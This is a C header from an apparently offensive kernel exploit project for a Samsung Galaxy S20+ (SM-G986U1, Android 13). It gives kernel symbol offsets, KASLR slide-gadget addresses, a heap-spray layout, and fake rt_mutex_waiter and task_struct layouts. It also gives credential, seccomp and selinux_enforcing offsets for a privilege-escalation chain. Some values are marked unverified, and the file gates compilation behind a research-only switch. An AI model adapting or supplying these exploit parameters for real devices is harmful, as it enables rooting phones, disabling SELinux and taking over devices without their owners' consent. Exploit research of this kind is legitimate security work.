#ifndef TARGET_H
#define TARGET_H

#ifndef GHOSTLOCK_ALLOW_Y2Q_CHYC1_RESEARCH_ONLY
#error "CHYC1 profile is research-only and unverified; explicitly opt in to compile it"
#endif

/*
 * Target: Samsung Galaxy S20+ 5G SM-G986U1 (y2q, Snapdragon 865), research profile
 *   firmware: G986U1UESCHYC1 (SPL 2025-03-01, Android 13)
 *   kernel  : Linux version 4.19.113-27095354 (clang 10.0.6) #1 SMP PREEMPT
 *             Wed Mar 5 20:16:00 KST 2025
 *   boot hdr: ANDROID! v2 (boot.img.lz4 from AP_G986U1UESCHYC1)
 *
 * Provenance: symbols/RELA/config are from this exact uploaded boot image.
 * Struct offsets noted below are checked against the image's init_task data
 * and disassembly or copied only where the 4.19 layout is stable. Runtime
 * address-space values and the actual exploit chain remain unverified.
 */

#define BUILD_VARIANT_LABEL "samsung_y2q_g986u1_chyc1_research"
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "unknown: verify ro.build.fingerprint on device"
#endif

/* ---------------- address space ----------------
 * CHYC1's embedded config selects the 39-bit arm64 VA layout. These are
 * build-derived candidates, not live-device measurements. The linear-map
 * base, per-boot memstart draw and KASLR slide still need runtime evidence.
 * P0_KERNEL_PHYS_LOAD below is inherited from the G988U profile and is not
 * established for this G986U1.
 */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL          /* [A] kallsyms _text */
#define P0_PAGE_OFFSET 0xffffffc000000000ULL             /* [A] candidate VA39 PAGE_OFFSET from config */
#define P0_PHYS_OFFSET 0x80000000ULL                     /* UNVERIFIED for this handset */
#define P0_KERNEL_PHYS_LOAD 0xA0001000ULL              /* UNVERIFIED: inherited G988U value; must be measured for G986U1 */
#define KERNELSNITCH_IDENTITY_START P0_PAGE_OFFSET       /* VA39 linear map; mm_struct candidates live here */
#define KERNELSNITCH_IDENTITY_END 0xffffffc400000000ULL /* 16GB upper bound, runtime-clamped from MemTotal */
#define DIRECT_MAP_BASE 0xffffffc000000000ULL           /* candidate linear-map base */
#define DIRECT_MAP_END 0xffffffc400000000ULL            /* candidate 16GB window */
#define VMEMMAP_START 0xffffffbf00000000ULL             /* candidate VA39 vmemmap */

#define PSELECT_WAITER_WORD_SHIFT 1                     /* UNVERIFIED runtime tuning; do not use yet */

/* ---------------- round-2 adaptation switches (4.19) ---------------- */
#define CFGOPS_4_19_STYLE 1        /* configfs_read_file/write_bin_file at .read/.write (not iter) */
#define KMALLOC_419 1              /* 3 cache types (NORMAL/RECLAIM/DMA), no cg caches */
#define KMALLOC_PIPE_INDEX 10       /* legacy pipe 16-slot bufs array: 16*0x28=640B -> kmalloc-1024 */
#define KMALLOC_PIPE_OBJ_SIZE 0x400
#define KMALLOC_CACHE_TYPES 3
#define ASHMEM_NAME_PREFIX_LEN 0    /* UNVERIFIED G986U1 ashmem prefix semantics */
#define ASHMEM_PREFIX_COUNT 0
#define MM_STRUCT_SZ 0x3d0                              /* [B] real: proc_caches_init size=976 */

/* ---------------- symbol offsets (off = sym - KIMAGE_TEXT_BASE) ----------------
 * Extracted via tools/extract_symbols.sh from the boot.img vmlinux.
 */
#define ASHMEM_MISC_FOPS_OFF 0x02ce51e8ULL              /* [A] RELA confirms ashmem_misc + 0x10 = miscdevice.fops slot */
#define ASHMEM_FOPS_OFF 0x01aec128ULL                  /* [A] ashmem_fops */
#define ASHMEM_IOCTL_OFF 0x00eb83f4ULL                 /* [A] ashmem_ioctl */
#define ASHMEM_COMPAT_IOCTL_OFF 0x00eb8c84ULL          /* [A] compat_ashmem_ioctl */
#define ASHMEM_MMAP_OFF 0x00eb8cdcULL                  /* [A] ashmem_mmap */
#define ASHMEM_OPEN_OFF 0x00eb8e5cULL                  /* [A] ashmem_open */
#define ASHMEM_RELEASE_OFF 0x00eb8ee4ULL               /* [A] ashmem_release */
#define ASHMEM_SHOW_FDINFO_OFF 0x00eb8fe4ULL           /* [A] ashmem_show_fdinfo */
#define CONFIGFS_READ_ITER_OFF 0x00316054ULL          /* [A] configfs_read_file (4.19: no read_iter) */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x00316554ULL      /* [A] configfs_write_bin_file */
#define COPY_SPLICE_READ_OFF 0x0029fa64ULL            /* [A] generic_file_splice_read */
#define NOOP_LLSEEK_OFF 0x0025a43cULL                  /* [A] noop_llseek */
#define INIT_TASK_OFF 0x02baf9c0ULL                    /* [A] init_task */
#define INIT_UTS_NS_OFF 0x02baf788ULL                  /* [A] init_uts_ns */
#define EMPTY_ZERO_PAGE_OFF 0x0245a000ULL              /* [A] empty_zero_page */
#define ROOT_TASK_GROUP_OFF 0x03191c00ULL              /* [A] root_task_group */
/* Samsung 4.19 uses the pre-5.6 plain global `selinux_enforcing`; the
 * CHYC1 image has this symbol and no `selinux_state` symbol. */
#define SELINUX_ENFORCING_OFF 0x0245d200ULL             /* [A] selinux_enforcing (int) */
#define SECURITY_HOOK_HEADS_OFF 0x02447be0ULL           /* [A] security_hook_heads */
#define KMALLOC_CACHES_OFF 0x024476e0ULL                /* [A] kmalloc_caches (4.19: 3 types) */
#define ANON_PIPE_BUF_OPS_OFF 0x019a2900ULL             /* [A] anon_pipe_buf_ops */

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)

/* ---------------- KASLR slide gadget (4.19 rb-gadget path) ----------------
 * CHYC1 .rela.dyn confirms random_table[8] is boot_id: entry+0x100
 * points at the boot_id string and entry+0x108 relocates to sysctl_bootid.
 * The read primitive itself remains unverified upstream.
 */
#define SLIDE_NFULNL_LOGGER_OFF 0x02ba5ea8ULL           /* [A] */
#define SLIDE_LOGGERS_0_1_OFF 0x02ba5dd0ULL             /* [A] &loggers[0][0], delta 0xd8 */
#define SLIDE_READ_PAIR_OFF 0x02c4d988ULL               /* [A] qword pair preceding boot_id data slot */
#define SLIDE_BOOTID_STRING_OFF 0x0218e937ULL           /* [A] boot_id procname string relocation */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x02c4d998ULL     /* [A] random_table[8].data slot */
#define SLIDE_SYSCTL_BOOTID_OFF 0x0332dcecULL           /* [A] sysctl_bootid buffer (.bss) */
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_WONLY_BOOTID 1                             /* UNVERIFIED runtime behavior */

#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_READ_PAIR_IMAGE (KIMAGE_TEXT_BASE + SLIDE_READ_PAIR_OFF)
#define SLIDE_BOOTID_STRING_IMAGE (KIMAGE_TEXT_BASE + SLIDE_BOOTID_STRING_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* ---------------- slide mirror scratch ----------------
 * Static image check: this page is inside CHYC1 .bss and has no kallsyms
 * symbol, ADR/ADRP code reference, or .rela.dyn relocation. It should be
 * zeroed by normal .bss init, but it has not been probed on a live device.
 */
#define SLIDE_MIRROR_MODE 1
#define SLIDE_MIRROR_LOCK_OFF 0x04070000ULL            /* [A] unused CHYC1 .bss page; runtime state unverified */
#define SLIDE_MIRROR_LOCK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_MIRROR_LOCK_OFF)
#define SLIDE_MIRROR_LOCK SLIDE_MIRROR_LOCK_IMAGE      /* link VA + per-boot KASLR slide */

/* ---------------- exploit-internal spray layout (target-independent) ---------------- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---------------- rt_mutex_waiter (4.19 form, CONFIG_DEBUG_RT_MUTEXES unset) ----------------
 * {tree_entry@0, pi_tree_entry@0x18, task@0x30, lock@0x38, prio@0x40,
 *  deadline@0x48}, size 0x50. 4.19 layout, cross-checked against CHYC1
 * rt_mutex field references. */
#define WAITER_LOCAL_OFF 0x80
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48

/* fake waiter spray layout (kernel-consumed fields at the 4.19 offsets above) */
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---------------- task_struct ----------------
 * Core anchors checked against CHYC1 init_task RELA/raw data and
 * disassembly. Values without a direct anchor follow 4.19 source arithmetic.
 */
#define FAKE_TASK_USAGE_OFF 0x68
#define FAKE_TASK_PRIO_OFF 0xac
#define FAKE_TASK_NORMAL_PRIO_OFF 0xb4
#define FAKE_TASK_TASK_GROUP_OFF 0x3d8                  /* sched_task_group (CGROUP_SCHED) */
#define FAKE_TASK_PI_LOCK_OFF 0x8c8
#define FAKE_TASK_PI_WAITERS_OFF 0x8e0
#define FAKE_TASK_PI_TOP_TASK_OFF 0x8f0
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x8f8

#define TASK_PI_LOCK_OFF 0x8c8
#define TASK_PI_WAITERS_OFF 0x8e0
#define TASK_PI_TOP_TASK_OFF 0x8f0
#define TASK_PI_BLOCKED_ON_OFF 0x8f8

#define MM_OWNER_OFF 0x378                               /* mm_struct.owner */
#define TASK_PID_OFF 0x640
#define TASK_TGID_OFF 0x644
#define TASK_REAL_PARENT_OFF 0x650
#define TASK_ATOMIC_FLAGS_OFF 0x608
#define TASK_REAL_CRED_OFF 0x7f0
#define TASK_CRED_OFF 0x7f8
#define TASK_COMM_OFF 0x800
#define TASK_TASKS_OFF 0x540
#define TASK_THREAD_GROUP_OFF 0x688
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x8a0

/* ---------------- configfs_buffer (4.19, fs/configfs/file.c) ---------------- [C] */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 96
#define CFG_BIN_BUFFER_OFF 104
#define CFG_BIN_BUFFER_SIZE_OFF 112
#define CFG_CB_MAX_SIZE_OFF 116

/* ---------------- cred / seccomp / selinux ---------------- [C] */
#define CRED_UID_OFF 4
#define CRED_SECUREBITS_OFF 36
#define CRED_CAPS_OFF 40
#define CRED_SECURITY_OFF 120
#define SELINUX_CRED_BLOB_OFF 0                         /* 4.19: direct task_security_struct* */
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11                              /* arm64 4.19 thread_info.h */
#define PFA_NO_NEW_PRIVS_BIT 0

/* ---------------- struct page ---------------- [C] */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---------------- pipe_inode_info ----------------
 * CHYC1 pipe_read/pipe_write disassembly confirms nrbufs, curbuf and bufs
 * offsets; the size and remaining fields follow the vendor 4.19 layout.
 */
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 16
#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#define PIPE_INODE_INFO_STRUCT_SIZE 0xb0
#define PIPE_INODE_INFO_SIZE 0xb0
#define PIPE_NRBUFS_OFF 0x60
#define PIPE_CURBUF_OFF 0x64
#define PIPE_BUFFERS_OFF 0x68
#define PIPE_READERS_OFF 0x6c
#define PIPE_WRITERS_OFF 0x70
#define PIPE_FILES_OFF 0x74
#define PIPE_TMP_PAGE_OFF 0x88
#define PIPE_BUFS_OFF 0xa0
#define PIPE_USER_OFF 0xa8

/* ---------------- file_operations (4.19) ---------------- [C] */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xc0
#define FOPS_SHOW_FDINFO_OFF 0xd8

#endif

